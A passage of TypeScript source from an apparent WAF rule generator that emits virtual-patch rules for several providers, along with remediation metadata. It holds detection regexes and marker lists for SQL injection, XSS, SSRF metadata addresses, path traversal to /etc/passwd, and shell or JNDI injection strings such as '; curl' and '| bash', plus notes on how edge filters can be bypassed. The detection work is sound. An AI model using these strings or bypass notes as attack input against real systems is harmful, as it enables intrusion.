      'Confirm redirect unit tests reject `https://evil.example`, `//evil.example`, `/\\evil.example`, and `javascript:` inputs, re-run Panoptes scan, and retire the temporary WAF rule.',
  },
  graphql_abuse: {
    label: 'GraphQL introspection & query abuse',
    shortSlug: 'graphql-abuse',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'config_hardening',
    falsePositiveNotes: [
      'Developer GraphiQL/Apollo Explorer tools or schema-sync CI jobs querying `__schema` will match introspection blocks.',
      'Observe in audit mode first and restrict introspection strictly to non-production or authenticated admin tools.',
    ],
    coverageGaps: [
      'WAF string inspection cannot compute exact GraphQL AST query cost, recursive fragment expansion, or resolver N+1 fan-out.',
      'Large or compressed GraphQL payloads exceeding WAF body inspection limits can bypass edge inspection.',
    ],
    rootCauseTemplate:
      'GraphQL server exposes schema introspection in production and/or lacks persisted queries, maximum depth, alias limits, and query cost enforcement.',
    fixPlanTemplate:
      'Disable GraphQL introspection in production, enforce maximum query depth, alias/batch limits, and query-complexity validation in the GraphQL server, or adopt persisted queries.',
    verificationTemplate:
      'Verify production GraphQL endpoint rejects `__schema` introspection, deep nested queries, and oversized batch arrays directly at the application layer, then retire the temporary WAF rule.',
  },
  sensitive_endpoint_exposure: {
    label: 'Sensitive endpoint or artifact exposure',
    shortSlug: 'sensitive-path',
    baseFalsePositiveRisk: 'low',
    remediationKind: 'config_hardening',
    falsePositiveNotes: [
      'Internal observability scrapers hitting `/metrics` or `/actuator/health` through the public edge may match if they do not use a private listener.',
      'Confirm monitoring traffic paths in audit mode before enforcing a 403 edge block.',
    ],
    coverageGaps: [
      'Blocking at the edge leaves the sensitive file or debug route reachable on the origin host or internal network.',
      'Path normalization differences, trailing slashes, or alternate virtual hosts can expose the same origin path if not removed at the server.',
    ],
    rootCauseTemplate:
      'Sensitive operational, source-control, documentation, or backup endpoints (such as `/.env`, `/.git`, `/actuator`, `/swagger`, `/debug`, `/metrics`) are served on a public listener.',
    fixPlanTemplate:
      'Remove secret/backup artifacts from web roots, disable debug/Swagger endpoints in production, bind `/metrics` and `/actuator` exclusively to private loopback/admin listeners, and rotate any exposed secrets.',
    verificationTemplate:
      'Verify direct origin requests return 404/403 without the edge WAF in front, confirm Panoptes surface check passes clean, and retire the temporary WAF rule.',
  },
  deserialization_prototype_pollution: {
    label: 'Unsafe deserialization / prototype pollution (CWE-502/1321)',
    shortSlug: 'deser-proto',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Payloads discussing JavaScript objects or serialized blobs in code-review or telemetry APIs can trigger `__proto__` or serialized-header signatures.',
      'Stage in audit mode on the affected route before enforcing.',
    ],
    coverageGaps: [
      'Unicode-escaped JSON keys (`\\u005f\\u005fproto\\u005f\\u005f`), compressed bodies, or non-standard serialization formats can bypass edge string inspection.',
      'Does not replace safe JSON parsing, `Object.create(null)` maps, or removal of unsafe native deserializers.',
    ],
    rootCauseTemplate:
      'Application merges untrusted object keys into JavaScript prototypes or deserializes untrusted binary/structured streams without strict schema validation.',
    fixPlanTemplate:
      'Replace unsafe merge helpers and native deserializers with strict Zod/schema validation, explicitly reject `__proto__`/`constructor`/`prototype` keys, and upgrade vulnerable libraries.',
    verificationTemplate:
      'Confirm fuzz and unit tests reject prototype-pollution keys and untrusted serialized payloads cleanly, re-run Panoptes scan, and retire the temporary WAF rule.',
  },
  crlf_header_smuggling: {
    label: 'CRLF injection / HTTP request smuggling (CWE-113/444)',
    shortSlug: 'crlf-smuggling',
    baseFalsePositiveRisk: 'low',
    remediationKind: 'config_hardening',
    falsePositiveNotes: [
      'Standards-compliant HTTP clients never send conflicting `Transfer-Encoding` and `Content-Length` headers or raw CRLF sequences in header values.',
      'Stage briefly in audit mode to confirm no legacy proxy emits malformed headers.',
    ],
    coverageGaps: [
      'Proxy-to-origin HTTP/1.1 keep-alive desynchronization behind the WAF or HTTP/2-to-HTTP/1.1 downgrade mismatches cannot be fixed solely by a custom edge rule.',
      'Does not sanitize server-side header writers that concatenate unsanitized newlines into response headers.',
    ],
    rootCauseTemplate:
      'Reverse proxy or application allows unvalidated CR/LF characters in HTTP headers or disagrees with upstream proxies on `Content-Length` / `Transfer-Encoding` framing.',
    fixPlanTemplate:
      'Strip or reject `\\r`/`\\n` in all outbound response headers, standardize HTTP/2 end-to-end or strict RFC 9112 framing across proxy and origin, and upgrade vulnerable HTTP server versions.',
    verificationTemplate:
      'Verify protocol-conformance and header-injection tests reject CR/LF and conflicting CL/TE requests at the origin, re-run Panoptes checks, and retire the temporary WAF rule.',
  },
  cors_csrf_guard: {
    label: 'CORS misconfiguration / missing CSRF protection',
    shortSlug: 'cors-csrf',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Legitimate cross-origin SPAs, mobile webviews, or server-to-server webhooks without a matching `Origin` header can be blocked if not allowlisted.',
      'Always observe matching `Origin` values in audit/log mode for 24-72 hours before enforcing.',
    ],
    coverageGaps: [
      'Does not fix overly permissive origin-reflection headers emitted by the origin server on `GET` responses or preflight requests.',
      'Cannot replace SameSite cookies, cryptographic CSRF tokens, or explicit origin allowlists in application middleware.',
    ],
    rootCauseTemplate:
      'Mutating endpoints lack strict `Origin`/CSRF validation or reflect arbitrary origins alongside `Access-Control-Allow-Credentials: true`.',
    fixPlanTemplate:
      'Configure an explicit static allowlist of trusted origins, never combine wildcard/reflected `Origin` with credentials, enforce `SameSite=Lax`/`Strict` cookies, and require CSRF tokens or `Sec-Fetch-Site` verification on state-changing routes.',
    verificationTemplate:
      'Verify cross-origin mutating requests from untrusted origins are rejected with 403 at the application layer and preflight responses omit untrusted origins, then retire the temporary WAF rule.',
  },
  cve_http_virtual_patch: {
    label: 'HTTP framework / web server CVE virtual patch',
    shortSlug: 'http-cve',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'dependency_upgrade',
    falsePositiveNotes: [
      'Virtual-patch signatures may match legitimate framework internal headers or edge-case content types if deployed without staging.',
      'Monitor audit/log hits for 24-72 hours and expedite the vendor package upgrade rather than relying on the edge signature.',
    ],
    coverageGaps: [
      'A virtual patch only blocks known public exploit indicators for this CVE and cannot protect against variant payloads or non-edge entry points.',
      'The vulnerable package/framework remains installed until upgraded and redeployed.',
    ],
    rootCauseTemplate:
      'Deployed HTTP framework or web-server package version contains a known vulnerability (CVE) reachable via inbound HTTP requests.',
    fixPlanTemplate:
      'Upgrade the affected framework or web-server dependency to the vendor-fixed release, rebuild and redeploy artifacts, and confirm the vulnerable version is absent from SBOM/lockfiles.',
    verificationTemplate:
      'Verify lockfile/container image SBOM and Panoptes vulnerability scan (`trivy`/`osv-scanner`) report the fixed package version with zero matching CVE findings, then retire the temporary WAF rule.',
  },
});

function bumpFalsePositiveRisk(risk: FalsePositiveRisk): FalsePositiveRisk {
  if (risk === 'low') return 'medium';
  if (risk === 'medium') return 'high';
  return 'high';
}

function stableHash32(input: string): number {
  let hash = 2166136261;
  for (let i = 0; i < input.length; i += 1) {
    hash ^= input.charCodeAt(i);
    hash = Math.imul(hash, 16777619);
  }
  return hash >>> 0;
}

const MODSEC_RULE_ID_MIN = 990100;
const MODSEC_RULE_ID_MAX = 999999;
const MODSEC_RULE_ID_SPAN = MODSEC_RULE_ID_MAX - MODSEC_RULE_ID_MIN + 1;
const MODSEC_CLASS_BUCKET_SIZE = 600;

/**
 * Deterministically assigns a ModSecurity rule ID in the custom range 990100..999999.
 * When `reservedIds` is provided, guarantees uniqueness via deterministic linear probing
 * within the attack class bucket first and then across the full custom range, recording
 * the allocated ID in `reservedIds`.
 */
export function allocateModSecurityRuleId(
  attackClass: WafAttackClass,
  ruleId: string,
  targetScope: string,
  reservedIds?: Set<number>
): number {
  const classIndex = Math.max(0, WAF_ATTACK_CLASSES.indexOf(attackClass));
  const bucketBase = MODSEC_RULE_ID_MIN + classIndex * MODSEC_CLASS_BUCKET_SIZE;
  const initialOffset =
    stableHash32(`${attackClass}|${ruleId}|${targetScope}`) % MODSEC_CLASS_BUCKET_SIZE;
  const preferred = bucketBase + initialOffset;

  if (!reservedIds) {
    return preferred;
  }

  for (let probe = 0; probe < MODSEC_CLASS_BUCKET_SIZE; probe += 1) {
    const candidate = bucketBase + ((initialOffset + probe) % MODSEC_CLASS_BUCKET_SIZE);
    if (!reservedIds.has(candidate)) {
      reservedIds.add(candidate);
      return candidate;
    }
  }

  const globalStart = preferred - MODSEC_RULE_ID_MIN;
  for (let probe = 0; probe < MODSEC_RULE_ID_SPAN; probe += 1) {
    const candidate = MODSEC_RULE_ID_MIN + ((globalStart + probe) % MODSEC_RULE_ID_SPAN);
    if (!reservedIds.has(candidate)) {
      reservedIds.add(candidate);
      return candidate;
    }
  }

  throw new Error(
    `Exhausted ModSecurity custom rule ID range (${MODSEC_RULE_ID_MIN}-${MODSEC_RULE_ID_MAX}).`
  );
}

// ---------------------------------------------------------------------------
// Provider Rule Builders (Cloudflare, AWS WAFv2, ModSecurity, NGINX, Cloud Armor, Fastly, Envoy)
// ---------------------------------------------------------------------------

interface AttackSignatureSpec {
  readonly wirefilterCondition: string;
  readonly celCondition: string;
  readonly fastlyVclCondition: string;
  readonly fastlyBodyBlind: boolean;
  readonly envoyStrategy: 'rbac_and_lua' | 'lua_body_and_query' | 'local_ratelimit';
  readonly envoyLuaMarkers: readonly string[];
  readonly envoyLuaInspectBody: boolean;
  readonly envoyLuaInspectUserAgent?: boolean | undefined;
  readonly envoyLuaMaxBodyBytes?: number | undefined;
  readonly envoyLuaCheckAuthHeaders?: boolean | undefined;
  readonly envoyLuaExpectedOrigin?: string | null | undefined;
  readonly envoyRbacHeaderName: string | null;
  readonly envoyRbacHeaderRegex: string | null;
  readonly envoyRbacPathRegex: string | null;
  readonly envoyIstioKind: 'AuthorizationPolicy' | 'EnvoyFilter';
  readonly modsecVariable: string;
  readonly modsecOperator: string;
  readonly modsecTransforms: string;
  readonly modsecPhase: 1 | 2;
  readonly modsecPreChain?:
    | { readonly variable: string; readonly operator: string; readonly transforms: string }
    | undefined;
  readonly nginxConditionDescription: string;
  readonly nginxRegexPattern: string;
  readonly nginxTargetVar: '$request_uri' | '$args' | '$http_header' | '$request_method';
  readonly nginxHeaderVar: string | null;
  readonly awsStatement: Record<string, unknown>;
  readonly cloudflareEnforceAction: 'block' | 'managed_challenge';
  readonly awsEnforceAction: 'Block' | 'Challenge';
  readonly isRateLimit: boolean;
}

function buildTargetScope(context: WafExtractedContext): string {
  const parts: string[] = [];
  if (context.hostname) parts.push(`host=${context.hostname}`);
  if (context.http_method) parts.push(`method=${context.http_method}`);
  if (context.route_path) {
    parts.push(`path=${context.route_path}`);
  } else {
    parts.push('path=/* (unscoped - narrow before enforcing)');
  }
  if (context.parameter_name) parts.push(`param=${context.parameter_name}`);
  if (context.header_name) parts.push(`header=${context.header_name}`);
  if (context.cve_id) parts.push(`cve=${context.cve_id}`);
  return sanitizeAsciiSingleLine(parts.join(' '), 500);
}

function buildRuleName(
  provider: NativeWafProvider,
  attackClass: WafAttackClass,
  context: WafExtractedContext
): string {
  const slug = ATTACK_CLASS_METADATA[attackClass].shortSlug;
  const routeSuffix = context.route_path
    ? context.route_path
        .replace(/[^A-Za-z0-9]+/g, '-')
        .replace(/^-+|-+$/g, '')
        .slice(0, 48)
    : 'generic';
  const cveSuffix = context.cve_id ? `-${context.cve_id.toLowerCase()}` : '';
  return sanitizeAsciiSingleLine(
    `panoptes-temp-${provider}-${slug}-${routeSuffix}${cveSuffix}`,
    200
  );
}

function wrapAwsWithScope(
  coreStatement: Record<string, unknown>,
  context: WafExtractedContext,
  includeRoute = true
): Record<string, unknown> {
  const clauses: Record<string, unknown>[] = [];
  if (context.hostname) {
    clauses.push({
      ByteMatchStatement: {
        SearchString: escapeAwsWafJsonString(context.hostname),
        FieldToMatch: { SingleHeader: { Name: 'host' } },
        TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
        PositionalConstraint: 'EXACTLY',
      },
    });
  }
  if (context.http_method) {
    clauses.push({
      ByteMatchStatement: {
        SearchString: escapeAwsWafJsonString(context.http_method),
        FieldToMatch: { Method: {} },
        TextTransformations: [{ Priority: 0, Type: 'NONE' }],
        PositionalConstraint: 'EXACTLY',
      },
    });
  }
  if (includeRoute && context.route_path) {
    clauses.push({
      ByteMatchStatement: {
        SearchString: escapeAwsWafJsonString(context.route_path.toLowerCase()),
        FieldToMatch: { UriPath: {} },
        TextTransformations: [
          { Priority: 0, Type: 'URL_DECODE' },
          { Priority: 1, Type: 'LOWERCASE' },
        ],
        PositionalConstraint: 'STARTS_WITH',
      },
    });
  }
  if (clauses.length === 0) return coreStatement;
  clauses.push(coreStatement);
  return {
    AndStatement: {
      Statements: clauses,
    },
  };
}

function buildWirefilterScopePrefix(context: WafExtractedContext): string[] {
  const parts: string[] = [];
  if (context.hostname) {
    parts.push(`http.host eq "${escapeWirefilterString(context.hostname)}"`);
  }
  if (context.http_method) {
    parts.push(`http.request.method eq "${escapeWirefilterString(context.http_method)}"`);
  }
  if (context.route_path) {
    parts.push(
      `starts_with(lower(http.request.uri.path), "${escapeWirefilterString(context.route_path.toLowerCase())}")`
    );
  }
  return parts;
}

function buildCelScopePrefix(context: WafExtractedContext): string[] {
  const parts: string[] = [];
  if (context.hostname) {
    parts.push(`request.headers['host'] == '${escapeCloudArmorCelString(context.hostname)}'`);
  }
  if (context.http_method) {
    parts.push(`request.method == '${escapeCloudArmorCelString(context.http_method)}'`);
  }
  if (context.route_path) {
    parts.push(
      `request.path.lower().startsWith('${escapeCloudArmorCelString(context.route_path.toLowerCase())}')`
    );
  }
  return parts;
}

function buildFastlyScopePrefix(context: WafExtractedContext, includeRoute: boolean): string[] {
  const parts: string[] = [];
  if (context.hostname) {
    parts.push(`std.tolower(req.http.host) == "${escapeVclString(context.hostname)}"`);
  }
  if (context.http_method) {
    parts.push(`req.method == "${escapeVclString(context.http_method)}"`);
  }
  if (includeRoute && context.route_path) {
    parts.push(
      `std.tolower(req.url.path) ~ "^${escapeVclRegex(context.route_path.toLowerCase())}"`
    );
  }
  return parts;
}

function buildAttackSignatureSpec(
  attackClass: WafAttackClass,
  context: WafExtractedContext
): AttackSignatureSpec {
  const param = context.parameter_name;
  const header = context.header_name;
  const paramSafeRegex = param ? escapeModSecurityRegex(param) : null;
  const paramWire = param ? escapeWirefilterString(param) : null;
  const paramVclRx = param ? escapeVclRegex(param.toLowerCase()) : null;

  switch (attackClass) {
    case 'sql_injection': {
      const sqliRegex =
        "(?:union\\s+all\\s+select|union\\s+select|select\\s+.{1,40}\\s+from|sleep\\s*\\(|benchmark\\s*\\(|pg_sleep\\s*\\(|waitfor\\s+delay|or\\s+1=1|'\\s*or\\s*'1'='1)";
      const cfSqliRegex =
        "(?:union(?:\\s|\\+|%20)+all(?:\\s|\\+|%20)+select|union(?:\\s|\\+|%20)+select|select(?:\\s|\\+|%20)+.{1,40}(?:\\s|\\+|%20)+from|sleep\\s*\\(|benchmark\\s*\\(|pg_sleep\\s*\\(|waitfor(?:\\s|\\+|%20)+delay|or(?:\\s|\\+|%20)+1=1|'\\s*or\\s*'1'='1)";
      const fastlySqliRx =
        "(?i)(union\\s+(all\\s+)?select|select\\s+.{1,40}\\s+from|sleep\\s*\\(|benchmark\\s*\\(|pg_sleep\\s*\\(|waitfor\\s+delay|or\\s+1=1|'\\s*or\\s*'1'='1)";
      return {
        wirefilterCondition: paramWire
          ? `(lower(http.request.uri.query) contains "${paramWire.toLowerCase()}=" and (lower(http.request.uri.query) matches "${escapeWirefilterString(cfSqliRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(cfSqliRegex)}"))`
          : `(lower(http.request.uri.query) matches "${escapeWirefilterString(cfSqliRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(cfSqliRegex)}")`,
        celCondition: `evaluatePreconfiguredWaf('sqli-v33-stable')`,
        fastlyVclCondition: paramVclRx
          ? `(std.tolower(req.url.qs) ~ "(^|&)${paramVclRx}=" && urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlySqliRx}")`
          : `urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlySqliRx}"`,
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          'union select',
          'union all select',
          'pg_sleep(',
          'sleep(',
          'benchmark(',
          'waitfor delay',
          'or 1=1',
          "' or '1'='1",
        ],
        envoyLuaInspectBody: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param
          ? `ARGS:${escapeModSecurityLiteral(param)}`
          : 'ARGS|ARGS_NAMES|REQUEST_BODY',
        modsecOperator: `@rx ${sqliRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription: 'Block common SQL injection query signatures',
        nginxRegexPattern:
          '(union(\\+|%20)+select|pg_sleep|sleep\\(|waitfor(\\+|%20)+delay|or(\\+|%20)+1=1)',
        nginxTargetVar: '$args',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  SqliMatchStatement: {
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'HTML_ENTITY_DECODE' },
                    ],
                  },
                },
                {
                  SqliMatchStatement: {
                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'HTML_ENTITY_DECODE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'cross_site_scripting': {
      const xssRegex =
        '(?:<\\s*script\\b|javascript\\s*:|on(?:error|load|mouseover|focus|click)\\s*=|<\\s*iframe\\b|<\\s*svg\\b[^>]*on\\w+\\s*=)';
      const cfXssRegex =
        '(?:<\\s*script\\b|%3c\\s*script\\b|javascript\\s*:|on(?:error|load|mouseover|focus|click)\\s*=|<\\s*iframe\\b|<\\s*svg\\b[^>]*on\\w+\\s*=)';
      const fastlyXssRx =
        '(?i)(<\\s*script\\b|javascript\\s*:|on(error|load|mouseover|focus|click)\\s*=|<\\s*iframe\\b|<\\s*svg\\b)';
      return {
        wirefilterCondition: paramWire
          ? `(lower(http.request.uri.query) contains "${paramWire.toLowerCase()}=" and (lower(http.request.uri.query) matches "${escapeWirefilterString(cfXssRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(cfXssRegex)}"))`
          : `(lower(http.request.uri.query) matches "${escapeWirefilterString(cfXssRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(cfXssRegex)}")`,
        celCondition: `evaluatePreconfiguredWaf('xss-v33-stable')`,
        fastlyVclCondition: paramVclRx
          ? `(std.tolower(req.url.qs) ~ "(^|&)${paramVclRx}=" && urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlyXssRx}")`
          : `urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlyXssRx}"`,
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          '<script',
          'javascript:',
          'onerror=',
          'onload=',
          'onmouseover=',
          '<iframe',
          '<svg',
        ],
        envoyLuaInspectBody: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param ? `ARGS:${escapeModSecurityLiteral(param)}` : 'ARGS|REQUEST_BODY',
        modsecOperator: `@rx ${xssRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:htmlEntityDecode,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block reflected script and event-handler XSS signatures in query string',
        nginxRegexPattern: '(<script|%3cscript|javascript:|onerror=|onload=|<svg)',
        nginxTargetVar: '$args',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  XssMatchStatement: {
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'HTML_ENTITY_DECODE' },
                    ],
                  },
                },
                {
                  XssMatchStatement: {
                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'HTML_ENTITY_DECODE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'ssrf': {
      const ssrfRegex =
        '(?:169\\.254\\.169\\.254|169\\.254\\.170\\.2|metadata\\.google\\.internal|metadata\\.goog|fd00:ec2::254|127\\.0\\.0\\.1|localhost|0\\.0\\.0\\.0|\\[::1\\]|10\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}|192\\.168\\.[0-9]{1,3}\\.[0-9]{1,3}|172\\.(?:1[6-9]|2[0-9]|3[0-1])\\.[0-9]{1,3}\\.[0-9]{1,3}|file://|gopher://|dict://)';
      const awsSsrfRegex =
        '(?:169\\.254\\.169\\.254|169\\.254\\.170\\.2|metadata\\.google\\.internal|127\\.0\\.0\\.1|localhost|file://|gopher://)';
      const fastlySsrfRx =
        '(?i)(169\\.254\\.169\\.254|169\\.254\\.170\\.2|metadata\\.google\\.internal|metadata\\.goog|fd00:ec2::254|127\\.0\\.0\\.1|localhost|0\\.0\\.0\\.0|\\[::1\\]|file://|gopher://|dict://)';
      return {
        wirefilterCondition: paramWire
          ? `(lower(http.request.uri.query) contains "${paramWire.toLowerCase()}=" and (lower(http.request.uri.query) matches "${escapeWirefilterString(ssrfRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(ssrfRegex)}"))`
          : `(lower(http.request.uri.query) matches "${escapeWirefilterString(ssrfRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(ssrfRegex)}")`,
        celCondition: `(request.query.lower().matches('.*(169\\\\.254\\\\.169\\\\.254|metadata\\\\.google\\\\.internal|127\\\\.0\\\\.0\\\\.1|localhost|file://|gopher://).*') || request.path.lower().contains('169.254.169.254'))`,
        fastlyVclCondition: paramVclRx
          ? `(std.tolower(req.url.qs) ~ "(^|&)${paramVclRx}=" && urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlySsrfRx}")`
          : `urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "${fastlySsrfRx}"`,
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          '169.254.169.254',
          '169.254.170.2',
          'metadata.google.internal',
          'metadata.goog',
          'fd00:ec2::254',
          '127.0.0.1',
          'localhost',
          '0.0.0.0',
          '[::1]',
          'file://',
          'gopher://',
          'dict://',
        ],
        envoyLuaInspectBody: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param ? `ARGS:${escapeModSecurityLiteral(param)}` : 'ARGS|REQUEST_BODY',
        modsecOperator: `@rx ${ssrfRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block cloud metadata and private-range SSRF target strings in query arguments',
        nginxRegexPattern:
          '(169\\.254\\.169\\.254|169\\.254\\.170\\.2|metadata\\.google\\.internal|127\\.0\\.0\\.1|localhost|file://|gopher://)',
        nginxTargetVar: '$args',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: awsSsrfRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: awsSsrfRegex,
                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'path_traversal': {
      const travRegex =
        '(?:\\.\\./|\\.\\.\\\\|%2e%2e%2f|%2e%2e/|%2e%2e%5c|/etc/passwd|/etc/shadow|/proc/self/)';
      const awsTravRegex = '(?:\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/proc/self)';
      return {
        wirefilterCondition: `(lower(http.request.uri) matches "${escapeWirefilterString(travRegex)}" or lower(http.request.uri.query) matches "${escapeWirefilterString(travRegex)}")`,
        celCondition: `evaluatePreconfiguredWaf('lfi-v33-stable')`,
        fastlyVclCondition:
          'urldecode(req.url) ~ "(?i)(\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/etc/shadow|/proc/self/)"',
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: ['../', '..\\', '%2e%2e', '/etc/passwd', '/etc/shadow', '/proc/self/'],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: '(?i).*(?:\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/proc/self).*',
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param
          ? `ARGS:${escapeModSecurityLiteral(param)}|REQUEST_URI`
          : 'REQUEST_URI|ARGS',
        modsecOperator: `@rx ${travRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block directory traversal dot-dot and local file inclusion probes',
        nginxRegexPattern: '(\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/proc/self)',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: awsTravRegex,
                    FieldToMatch: { UriPath: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: awsTravRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'command_injection_rce': {
      const rceRegex =
        '(?:\\$\\{jndi:(?:ldap|ldaps|rmi|dns|iiop|http):|class\\.module\\.classloader|\\$\\(|`[^`]{1,80}`|;\\s*(?:cat|id|whoami|uname|curl|wget|sh|bash|nc|python|perl)\\b|\\|\\s*(?:sh|bash|id|whoami|cat)\\b|\\{\\{[^}]{0,200}\\}\\})';
      const awsRceRegex =
        '(?:\\$\\{jndi:|class\\.module\\.classloader|;\\s*(?:cat|id|whoami|curl|wget|sh|bash)\\b)';
      return {
        wirefilterCondition: `(lower(http.request.uri) matches "${escapeWirefilterString(rceRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(rceRegex)}" or lower(http.user_agent) contains "${escapeWirefilterString('${jndi:')}")`,
        celCondition: `(evaluatePreconfiguredWaf('rce-v33-stable') || request.headers['user-agent'].lower().contains('\${jndi:'))`,
        fastlyVclCondition:
          '(urldecode(regsuball(req.url, "\\+", " ")) ~ "(?i)(\\$\\{jndi:(ldap|ldaps|rmi|dns|iiop|http):|class\\.module\\.classloader|\\$\\(|`[^`]{1,80}`|;\\s*(cat|id|whoami|uname|curl|wget|sh|bash|nc|python|perl)\\b|\\|\\s*(sh|bash|id|whoami|cat)\\b)" || req.http.User-Agent ~ "(?i)\\$\\{jndi:")',
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          '${jndi:',
          'class.module.classloader',
          '$(',
          '; cat ',
          ';id',
          '; id',
          ';whoami',
          '; whoami',
          ';sh',
          '; sh',
          ';bash',
          '; bash',
          '| sh',
          '| bash',
          '{{',
        ],
        envoyLuaInspectBody: true,
        envoyLuaInspectUserAgent: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param
          ? `ARGS:${escapeModSecurityLiteral(param)}|REQUEST_HEADERS`
          : 'ARGS|REQUEST_BODY|REQUEST_HEADERS',
        modsecOperator: `@rx ${rceRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block shell command injection, JNDI, and expression RCE indicators',
        nginxRegexPattern:
          '(\\$\\{jndi:|class\\.module\\.classloader|\\$\\(|;(\\+|%20)*(sh|bash|cat|id|whoami|curl|wget))',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: awsRceRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: awsRceRegex,
